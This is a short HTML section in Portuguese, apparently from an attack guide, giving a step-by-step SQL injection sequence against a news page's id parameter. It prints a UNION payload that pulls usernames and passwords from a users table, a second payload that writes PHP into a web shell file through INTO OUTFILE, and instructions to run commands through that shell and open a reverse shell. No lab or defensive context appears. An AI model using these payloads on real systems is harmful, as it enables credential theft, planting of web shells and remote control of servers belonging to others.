<section>
    <h2>Sequência para SQL Injection</h2>
    <p>Na lista de notícias escolha Abrir notícia e substitua o parâmetro id pelo payload.</p>
    <pre>1 union select 1,concat(usuario,':',senha) from usuarios-- -</pre>
    <p>Use o erro exibido para ajustar consultas e ative funções como load_file ou into outfile para executar comandos do sistema, por exemplo:</p>
    <pre>1 union select 1,"[codigo php]" into outfile '/var/www/html/webshell.php'-- -</pre>
    <p>Depois acesse /webshell.php?cmd=id para confirmar e gerar o shell reverso.</p>
</section>